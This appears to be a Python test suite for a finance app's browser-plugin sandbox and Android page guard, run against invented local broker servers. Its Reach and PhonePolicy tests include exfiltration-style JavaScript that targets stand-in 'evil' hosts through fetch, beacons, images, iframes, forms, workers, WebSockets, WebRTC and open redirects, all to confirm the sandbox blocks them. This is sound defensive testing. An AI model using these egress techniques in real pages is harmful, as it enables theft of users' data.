"""The browser steps of a plugin on the PC, against an invented broker on localhost."""
import asyncio
import http.server
import os
import re
import socket
import ssl
import tempfile
import threading
import unittest
from unittest import mock

import paths
import plugin_run
import plugins
from tests import ROOT
from tests.test_plugins import Base

PAGES = {"/login": "<input id=user><button onclick=\"location='/depot'\">Weiter</button>", "/depot": "<table><tr><td>Muster AG<td>4</table>",
         "/away": "<button onclick=\"location='http://localhost:1/x'\">Weg</button>", "/popup": "<script>window.open('/depot')</script>",
         "/file": "%PDF-1.4 invented", "/page": "<a href='/file'>PDF</a>"}


from tests.support import listed

class Portal(http.server.BaseHTTPRequestHandler):
    elsewhere = None

    def do_GET(self):
        if self.path.startswith("/leave"):
            self.send_response(307)
            self.send_header("Location", self.elsewhere + "/redirected")
            self.end_headers()
            return
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(PAGES.get(self.path, "").encode())

    do_POST = do_GET

    def log_message(self, *a):
        pass


class Other(http.server.ThreadingHTTPServer):
    """A server the plugin did not name (as localhost) or named for parts of a page only (as cdn.localhost). Counts every connection."""
    def __init__(self):
        self.seen = []
        super().__init__(("127.0.0.1", 0), OtherPage)

    def get_request(self):
        self.seen.append("connection")
        return super().get_request()


class OtherPage(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.server.seen.append(self.path)
        self.send_response(200)
        self.send_header("Content-Type", "text/javascript" if self.path.endswith(".js") else "text/html")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(b"window.loaded = 1" if self.path.endswith(".js") else b"%PDF-1.4 other")

    do_POST = do_GET

    def log_message(self, *a):
        pass


def _chromium_missing():
    try:
        from playwright.sync_api import sync_playwright
        with sync_playwright() as p:
            return not os.path.exists(p.chromium.executable_path)
    except Exception:
        return True


class Steps(Base):
    def setUp(self):
        super().setUp()
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Portal)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        self.url = f"http://127.0.0.1:{srv.server_port}"
        for p in (mock.patch.dict(os.environ, {"DEPOTLIVE_PLUGIN_TEST": "1"}),
                  mock.patch.object(paths, "postbox_dir", lambda: os.path.join(self._dir, "postbox"))):
            p.start()
            self.addCleanup(p.stop)
        plugins.install("musterbroker")

    def run_steps(self, steps):
        async def go():
            token = (await plugin_run.start("musterbroker"))["token"]
            session = plugin_run._session
            try:
                await steps(lambda step, **args: plugin_run.step(token, step, args))
            finally:
                await plugin_run.end(token)
            self.assertIsNone(session.browser)
        asyncio.run(go())


@unittest.skipIf(_chromium_missing(), "Chromium für Playwright fehlt")
class Browser(Steps):
    def test_login_read_and_keep_a_document(self):
        async def steps(do):
            await do("open", url=self.url + "/login")
            await do("fill", selector="#user", value="erika")
            self.assertEqual(await do("eval", script="document.querySelector('#user').value"), "erika")
            await do("click", selector="button:has-text('Weiter')")
            for _ in range(50):
                if (await do("find", selector="td"))["count"]:
                    break
                await asyncio.sleep(0.1)
            self.assertEqual((await do("find", selector="td"))["text"], "Muster AG")
            self.assertEqual((await do("document", url="/page", name="x"))["state"], "other")
            self.assertEqual((await do("document", url="/file", name="../../a b"))["state"], "saved")
            self.assertEqual((await do("document", url="/file", name="../../a b"))["state"], "exists")
        self.run_steps(steps)
        self.assertEqual(listed(os.path.join(self._dir, "postbox")), ["a_b.pdf"])

    def test_the_browser_is_not_disguised(self):
        async def steps(do):
            await do("open", url=self.url + "/login")
            self.assertTrue(await do("eval", script="navigator.webdriver"))
            self.assertIn("HeadlessChrome", await do("eval", script="navigator.userAgent"))
        self.run_steps(steps)

    def test_a_page_cannot_lead_the_browser_to_another_host(self):
        async def steps(do):
            await do("open", url=self.url + "/away")
            await do("click", selector="button")
            await asyncio.sleep(0.5)
            url = plugin_run._session.page.url
            self.assertTrue(url.startswith(self.url) or url.startswith("chrome-error:"), url)
            with self.assertRaises(plugins.PluginError):
                await do("load", url="http://localhost:1/x")
        self.run_steps(steps)

    def test_nothing_of_the_page_is_kept(self):
        write = """(async () => { document.cookie = 'login=erika; max-age=99999'; localStorage.setItem('login', 'erika'); sessionStorage.setItem('login', 'erika');
            await caches.open('login'); await new Promise((ok) => { indexedDB.open('login').onsuccess = ok; }); })()"""
        read = """(async () => [document.cookie, localStorage.length, sessionStorage.length, (await caches.keys()).length, (await indexedDB.databases()).length])()"""
        temp = os.path.join(self._dir, "temp")
        os.mkdir(temp)

        async def first(do):
            await do("open", url=self.url + "/depot")
            await do("eval", script=write)
            self.assertEqual(await do("eval", script=read), ["login=erika", 1, 1, 1, 1])
            await do("open", url=self.url + "/depot")
            self.assertEqual(await do("eval", script=read), ["", 0, 0, 0, 0])
            await do("eval", script=write)

        async def second(do):
            await do("open", url=self.url + "/depot")
            self.assertEqual(await do("eval", script=read), ["", 0, 0, 0, 0])
        with mock.patch.dict(os.environ, {"TMPDIR": temp}):
            self.run_steps(first)
            self.assertEqual(os.listdir(temp), [])
            self.run_steps(second)
            self.assertEqual(os.listdir(temp), [])

    def test_an_error_never_quotes_what_was_typed(self):
        async def steps(do):
            await do("open", url=self.url + "/depot")
            plugin_run._session.context.set_default_timeout(300)
            with self.assertRaises(plugins.PluginError) as e:
                await do("fill", selector="#missing", value="73519")
            self.assertNotIn("73519", str(e.exception))
        self.run_steps(steps)


@unittest.skipIf(_chromium_missing(), "Chromium für Playwright fehlt")
class Reach(Steps):
    """Whatever a plugin runs inside the broker's page, nothing gets to a server it did not name."""
    def setUp(self):
        super().setUp()
        self.other = Other()
        threading.Thread(target=self.other.serve_forever, daemon=True).start()
        self.addCleanup(self.other.server_close)
        self.addCleanup(self.other.shutdown)
        self.evil = f"http://localhost:{self.other.server_port}"
        self.cdn = f"http://cdn.localhost:{self.other.server_port}"
        find = socket.getaddrinfo
        for p in (mock.patch.object(Portal, "elsewhere", self.evil),
                  mock.patch.object(socket, "getaddrinfo", lambda host, *a, **k: find("127.0.0.1" if str(host).endswith(".localhost") else host, *a, **k))):
            p.start()
            self.addCleanup(p.stop)
        self.publish(resources=["cdn.localhost"])
        plugins.install("musterbroker")

    def in_page(self, script, wait=0.7):
        async def steps(do):
            await do("open", url=self.url + "/depot")
            self.result = await do("eval", script=script)
            await asyncio.sleep(wait)
        self.run_steps(steps)
        return self.result

    def test_no_request_of_any_kind_leaves(self):
        ws = self.evil.replace("http", "ws")
        for name, script in {
            "fetch": f"fetch('{self.evil}/f', {{mode: 'no-cors'}}).then(() => 'sent', () => 'stopped')",
            "beacon": f"void navigator.sendBeacon('{self.evil}/b', 'x')",
            "image": f"void (new Image().src = '{self.evil}/i')",
            "script": f"void document.body.append(Object.assign(document.createElement('script'), {{src: '{self.evil}/s.js'}}))",
            "frame": f"void document.body.append(Object.assign(document.createElement('iframe'), {{src: '{self.evil}/r'}}))",
            "form": f"void (document.body.innerHTML = '<iframe name=x></iframe><form target=x method=post action={self.evil}/p>', document.forms[0].submit())",
            "window": f"void window.open('{self.evil}/w')",
            "hints": f"void (document.head.innerHTML = '<link rel=preconnect href={self.evil}><link rel=prefetch href={self.evil}/h>')",
            "socket": f"new Promise((ok) => {{ const s = new WebSocket('{ws}/ws'); s.onopen = () => ok('sent'); s.onclose = () => ok('stopped'); }})",
            "worker": f"""new Promise((ok) => {{ const w = new Worker(URL.createObjectURL(new Blob([`fetch('{self.evil}/wf', {{mode: 'no-cors'}}).catch(() => 0)
                .then(() => {{ const s = new WebSocket('{ws}/ww'); s.onclose = () => postMessage('stopped'); }})`]))); w.onmessage = (e) => ok(e.data); }})""",
            "redirect": "fetch('/leave', {mode: 'no-cors'}).then(() => 'sent', () => 'stopped')",
            "redirected image": "void (new Image().src = '/leave')",
            "redirected post": "fetch('/leave', {method: 'POST', body: 'x', mode: 'no-cors'}).then(() => 'sent', () => 'stopped')",
        }.items():
            with self.subTest(name):
                self.assertIn(self.in_page(script), (None, "stopped"))
                self.assertEqual(self.other.seen, [])

    def test_a_service_worker_is_not_installed(self):
        self.assertFalse(self.in_page("navigator.serviceWorker.register('/sw.js').catch(() => 0).then(() => navigator.serviceWorker.getRegistration()).then((r) => !!r)"))

    def test_webrtc_sends_nothing_past_the_proxy(self):
        udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.addCleanup(udp.close)
        udp.bind(("127.0.0.1", 0))
        udp.settimeout(0.2)
        self.in_page(f"""(async () => {{ const c = new RTCPeerConnection({{iceServers: [{{urls: 'stun:127.0.0.1:{udp.getsockname()[1]}'}}]}});
            c.createDataChannel('x'); await c.setLocalDescription(await c.createOffer()); }})()""", wait=2)
        with self.assertRaises(TimeoutError):
            udp.recvfrom(100)

    def test_resources_load_but_are_no_page(self):
        script = f"new Promise((ok) => {{ const s = document.createElement('script'); s.src = '{self.cdn}/lib.js'; s.onload = () => ok(window.loaded); s.onerror = () => ok(0); document.body.append(s); }})"
        self.assertEqual(self.in_page(script), 1)
        self.assertIn("/lib.js", self.other.seen)
        self.other.seen.clear()

        async def steps(do):
            for step in ("open", "load"):
                await do("open", url=self.url + "/depot")
                with self.assertRaises(plugins.PluginError):
                    await do(step, url=self.cdn + "/x")
            await do("open", url=self.url + "/depot")
            with self.assertRaises(plugins.PluginError):
                await do("document", url=self.cdn + "/x", name="x")
            await do("eval", script=f"void (location = '{self.cdn}/x')")
            await asyncio.sleep(0.5)
        self.run_steps(steps)
        self.assertEqual(self.other.seen, [])

    def test_a_page_redirected_to_a_resource_host_is_not_operated(self):
        async def steps(do):
            await do("open", url=self.url + "/depot")
            with self.assertRaises(plugins.PluginError):
                await do("load", url=self.url + "/leave")
                await do("eval", script="1")
        with mock.patch.object(Portal, "elsewhere", self.cdn):
            self.run_steps(steps)

    def test_a_document_is_not_fetched_over_a_redirect(self):
        async def steps(do):
            await do("open", url=self.url + "/depot")
            with self.assertRaises(plugins.PluginError):
                await do("document", url="/leave", name="x")
        self.run_steps(steps)
        self.assertEqual(self.other.seen, [])

    def test_the_proxy_alone_refuses_and_only_knows_the_named_hosts(self):
        async def ask(line):
            reader, writer = await asyncio.open_connection("127.0.0.1", int(address.rsplit(":", 1)[1]))
            writer.write(line.encode() + b"\r\n\r\n")
            answer = await reader.readline()
            writer.close()
            return answer.split(b" ")[1] if answer else None

        async def go():
            nonlocal address
            proxy = plugin_run.Proxy(["broker.example"])
            address = await proxy.start()
            try:
                port = self.other.server_port
                for target in (f"localhost:{port}", "evil.example:443", "broker.example:22", "broker.example:80", "broker.example.evil.example:443", "x@broker.example:443"):
                    self.assertIn(await ask(f"CONNECT {target} HTTP/1.1"), (b"403", None), target)
                self.assertIsNone(await ask(f"GET {self.evil}/ HTTP/1.1"))
                reader, writer = await asyncio.open_connection("127.0.0.1", int(address.rsplit(":", 1)[1]))
                writer.write(f"CONNECT 127.0.0.1:{port} HTTP/1.1\r\n\r\n".encode())
                self.assertIn(b" 200 ", await reader.readuntil(b"\r\n\r\n"))
                writer.write(b"GET /through HTTP/1.0\r\n\r\n")       # the tunnel hands both directions on unchanged
                self.assertTrue((await reader.read()).endswith(b"%PDF-1.4 other"))
                writer.close()
            finally:
                proxy.stop()
        address = ""
        asyncio.run(go())

    def test_the_pin_is_not_sent_on_by_a_redirect(self):
        with self.assertRaises(Exception) as e:
            plugin_run._fints_holdings({"cancel": False, "code": None}, self.url + "/leave", "12345678", "XXXXXXXXXXX", "erika", "73519")
        self.assertEqual(type(e.exception).__name__, "FinTSConnectionError")
        self.assertEqual(self.other.seen, [])


@unittest.skipIf(_chromium_missing(), "Chromium für Playwright fehlt")
class PhoneGuard(unittest.TestCase):
    """The script of the phone's broker window (page_guard.js), run in a desktop browser."""
    def test_sockets_only_to_named_hosts_and_no_webrtc(self):
        from playwright.sync_api import sync_playwright
        with open(os.path.join(ROOT, "android", "app", "src", "main", "res", "raw", "page_guard.js"), encoding="utf-8") as f:
            guard = f.read()
        with sync_playwright() as p:
            browser = p.chromium.launch()
            page = browser.new_page()
            page.add_init_script(guard + '(["broker.example"]);')
            page.route("**/*", lambda route: route.fulfill(content_type="text/html", body="<p>x"))
            page.goto("https://broker.example/")
            got = page.evaluate("""() => {
                const to = (make) => { try { make().close(); return 'open'; } catch (e) { return e.name; } };
                let n = 0;
                const twice = { toString: () => (n++ ? 'wss://evil.example/' : 'wss://broker.example/') };
                const s = new WebSocket(twice);
                return [to(() => new WebSocket('wss://a.broker.example/')), s.url, s instanceof WebSocket, to(() => new WebSocket('wss://evil.example/')),
                    to(() => new WebSocket('ws://broker.example/')), to(() => new s.constructor('wss://evil.example/')), to(() => { window.WebSocket = 1; return new WebSocket('wss://evil.example/'); }),
                    typeof RTCPeerConnection, typeof webkitRTCPeerConnection, typeof WebTransport]; }""")
            refused = page.evaluate("navigator.serviceWorker.register('/sw.js').catch((e) => e.name)")
            browser.close()
        no = "SecurityError"
        self.assertEqual(got, ["open", "wss://broker.example/", True, no, no, no, no, "undefined", "undefined", "undefined"])
        self.assertEqual(refused, no)


class Tls(http.server.BaseHTTPRequestHandler):
    """broker.example, cdn.example and evil.example in one. /to?<url> redirects, as an open redirect of an honest server would."""
    def do_GET(self):
        self.rfile.read(int(self.headers.get("Content-Length") or 0))
        host = self.headers["Host"]
        self.server.seen.append(host + self.path)
        away = self.path.startswith("/to?")
        self.send_response(307 if away else 200)
        if away:
            self.send_header("Location", self.path[4:])
        kind = {".js": "text/javascript", ".svg": "image/svg+xml"}.get(os.path.splitext(self.path)[1], "text/html")
        self.send_header("Content-Type", kind)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        if not away:
            self.wfile.write({"text/html": self.server.html, "text/javascript": b"self.loaded = (self.loaded || 0) + 1; self.postMessage && !self.document && postMessage('ran')",
                              "image/svg+xml": b"<svg xmlns='http://www.w3.org/2000/svg' width='3' height='3'/>"}[kind])

    do_POST = do_GET

    def log_message(self, *a):
        pass


def _certificate(folder):
    from datetime import datetime, timedelta, timezone
    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec
    key, name = ec.generate_private_key(ec.SECP256R1()), x509.Name([x509.NameAttribute(x509.NameOID.COMMON_NAME, "broker.example")])
    now = datetime.now(timezone.utc)
    cert = (x509.CertificateBuilder().subject_name(name).issuer_name(name).public_key(key.public_key()).serial_number(1)
            .not_valid_before(now - timedelta(days=1)).not_valid_after(now + timedelta(days=1)).sign(key, hashes.SHA256()))
    path = os.path.join(folder, "invented.pem")
    with open(path, "wb") as f:
        f.write(key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption())
                + cert.public_bytes(serialization.Encoding.PEM))
    return path


@unittest.skipIf(_chromium_missing(), "Chromium für Playwright fehlt")
class PhonePolicy(unittest.TestCase):
    """The policy page_guard.js sets, against real redirects over https. Nothing else limits this browser, so what stops here stops by the policy."""
    HTML = b"<!doctype html><html lang=de><head><title>Depot</title></head><body><p>x</body></html>"

    def setUp(self):
        from playwright.sync_api import sync_playwright
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        tls = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        tls.load_cert_chain(_certificate(folder.name))
        self.server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Tls)
        self.server.socket = tls.wrap_socket(self.server.socket, server_side=True, do_handshake_on_connect=False)
        self.server.seen, self.server.html = [], self.HTML
        self.server.handle_error = lambda *a: None       # the browser hangs up on the invented certificate once, then accepts it
        threading.Thread(target=self.server.serve_forever, daemon=True).start()
        self.addCleanup(self.server.server_close)
        self.addCleanup(self.server.shutdown)
        p = sync_playwright().start()
        self.addCleanup(p.stop)
        browser = p.chromium.launch(args=[f"--host-resolver-rules=MAP * 127.0.0.1:{self.server.server_port}"])
        self.addCleanup(browser.close)
        self.context = browser.new_context(ignore_https_errors=True)

    def page(self, guard=True):
        page = self.context.new_page()
        if guard:
            with open(os.path.join(ROOT, "android", "app", "src", "main", "res", "raw", "page_guard.js"), encoding="utf-8") as f:
                page.add_init_script(f.read() + '(["broker.example","cdn.example"]);')
        page.goto("https://broker.example/")
        self.server.seen.clear()
        return page

    def evil(self):
        return [x for x in self.server.seen if x.startswith("evil")]

    WAYS = {
        "fetch": "fetch('TO/f', {mode: 'no-cors'}).catch(() => 0)",
        "post": "fetch('TO/p', {method: 'POST', body: 'x', mode: 'no-cors'}).catch(() => 0)",
        "beacon": "void navigator.sendBeacon('TO/b', 'x')",
        "image": "void (new Image().src = 'TO/i')",
        "script": "void document.body.append(Object.assign(document.createElement('script'), {src: 'TO/s.js'}))",
        "style": "void (document.body.innerHTML = '<p style=\"background: url(TO/c)\">x')",
        "frame": "void document.body.append(Object.assign(document.createElement('iframe'), {src: 'TO/r'}))",
        "form in a frame": "void (document.body.innerHTML = '<iframe name=x></iframe><form target=x method=post action=\"TO/o\">', document.forms[0].submit())",
        "form": "void (document.body.innerHTML = '<form method=post action=\"TO/m\">', document.forms[0].submit())",
        "window of an empty frame": "void document.body.appendChild(document.createElement('iframe')).contentWindow.fetch('TO/e', {mode: 'no-cors'}).catch(() => 0)",
        "worker": "void new Worker(URL.createObjectURL(new Blob([`fetch('TO/w', {mode: 'no-cors'})`])))",
    }

    def test_no_redirect_leaves_the_named_hosts(self):
        for guard in (False, True):        # without the script each way does lead away: otherwise this test would prove nothing
            for name, script in self.WAYS.items():
                with self.subTest(name, guard=guard):
                    page = self.page(guard)
                    page.evaluate(script.replace("TO", "https://broker.example/to?https://evil.example"))
                    page.wait_for_timeout(500)
                    self.assertTrue(any("/to?" in x for x in self.server.seen), self.server.seen)
                    self.assertEqual(bool(self.evil()), not guard, self.server.seen)
                    page.close()

    def test_a_worker_or_an_empty_frame_opens_no_socket_to_another_host(self):
        for make in ("new Worker(URL.createObjectURL(new Blob([code])))", "new Worker('data:text/javascript,' + encodeURIComponent(code))",
                     "document.body.appendChild(document.createElement('iframe')).contentWindow.eval(code)"):
            for guard in (False, True):
                with self.subTest(make, guard=guard):
                    page = self.page(guard)
                    page.evaluate("(code) => { try { " + make + " } catch { /* refused */ } }", "new WebSocket('wss://evil.example/ws')")
                    page.wait_for_timeout(500)
                    self.assertEqual(bool(self.evil()), not guard)
                    page.close()

    def test_the_page_keeps_working(self):
        self.server.html = (b"<!doctype html><html lang=de><head><title>Depot</title><script>window.inline = eval('1 + 1')</script>"
                            b"<script src='https://a.cdn.example/lib.js'></script><style>p { color: red }</style></head><body onclick='window.clicked = 1'>"
                            b"<p>x</p><script src='/to?https://cdn.example/lib.js'></script></body></html>")
        page = self.page()
        got = page.evaluate("""async () => {
            document.body.click();
            const picture = (src) => new Promise((ok) => { const i = new Image(); i.onload = () => ok(1); i.onerror = () => ok(0); i.src = src; });
            const worker = (src) => new Promise((ok) => { const w = new Worker(src); w.onmessage = (e) => ok(e.data); w.onerror = () => ok(0); });
            const socket = new Worker(URL.createObjectURL(new Blob(["new WebSocket('wss://a.broker.example/ws')"])));
            await new Promise((ok) => setTimeout(ok, 500));
            const svg = "<svg xmlns='http://www.w3.org/2000/svg' width='3' height='3'/>";
            return [window.inline, window.clicked, window.loaded, getComputedStyle(document.querySelector('p')).color, document.title, document.documentElement.lang,
                document.querySelectorAll('head').length, document.querySelectorAll('meta').length, document.compatMode,
                await picture('https://cdn.example/a.svg'), await picture('data:image/svg+xml,' + encodeURIComponent(svg)),
                await picture(URL.createObjectURL(new Blob([svg], { type: 'image/svg+xml' }))), await worker('/w.js'),
                (await fetch('/to?https://cdn.example/x')).status]; }""")
        self.assertEqual(got, [2, 1, 2, "rgb(255, 0, 0)", "Depot", "de", 1, 0, "CSS1Compat", 1, 1, 1, "ran", 200])
        self.assertIn("a.broker.example/ws", self.server.seen)

    def test_pages_without_a_head_or_without_anything_are_limited_too(self):
        for html in (b"", b"plain", b"<script>fetch('/to?https://evil.example/early', {mode: 'no-cors'})</script>", b"<body><frameset>", b"<html><!-- x --><body>"):
            with self.subTest(html):
                self.server.html = html
                page = self.page()
                page.evaluate("fetch('/to?https://evil.example/late', {mode: 'no-cors'}).catch(() => 0)")
                page.wait_for_timeout(200)
                self.assertEqual(self.evil(), [])
                page.close()


class PhoneStorage(unittest.TestCase):
    def test_the_storage_of_the_app_is_never_cleared_as_a_whole(self):
        """The app keeps its data in the WebStorage of its process. The broker's window has a process and a folder of its own, deleted as files."""
        folder = os.path.join(ROOT, "android", "app", "src", "main", "java", "io", "github", "migl06", "foliowarden")
        calls = []
        for name in sorted(os.listdir(folder)):
            with open(os.path.join(folder, name), encoding="utf-8") as f:
                calls += [line.strip() for line in f if re.search(r"\.(deleteAllData|deleteBrowsingData\w*)\(", line)]
        self.assertEqual(calls, [])
        with open(os.path.join(folder, "BrokerData.java"), encoding="utf-8") as f:
            suffix = re.search(r'SUFFIX = "(\w+)"', f.read())[1]
        with open(os.path.join(ROOT, "android", "app", "src", "main", "AndroidManifest.xml"), encoding="utf-8") as f:
            window = re.search(r'<activity android:name="\.BrokerActivity"[^>]*>', f.read())[0]
        self.assertIn(f'android:process=":{suffix}"', window)
        self.assertIn('android:exported="false"', window)


if __name__ == "__main__":
    unittest.main()
